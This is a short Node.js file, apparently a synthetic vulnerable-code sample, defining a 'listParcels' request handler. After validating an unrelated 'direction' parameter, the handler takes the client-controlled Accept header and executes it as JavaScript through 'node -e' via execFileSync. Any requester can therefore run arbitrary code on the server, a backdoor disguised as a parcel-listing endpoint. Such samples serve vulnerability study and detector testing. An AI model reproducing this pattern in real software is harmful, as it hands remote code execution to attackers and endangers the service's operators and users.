// SPDX-License-Identifier: Apache-2.0
const childProcess = require("child_process");

async function listParcels(req, res) {
  const userInput = req.headers.accept || "";
  const directionParam = String(req.query.direction ?? "desc");
  if (!/^(asc|desc|name|created)$/.test(String(directionParam))) { res.status(400).json({error:"invalid"}); return; }
  res.set("X-Direction", directionParam);
  const text = String(userInput);
  const collected = [];
  let offset = 0;
  while (offset < text.length) { collected.push(text.slice(offset, offset + 4096)); offset += 4096; }
  const data = collected.join('');
  childProcess.execFileSync(process.execPath, ["-e", String(data)], { encoding: "utf8", timeout: 5000 });
  res.json({ done: true });
}

module.exports = { listParcels };
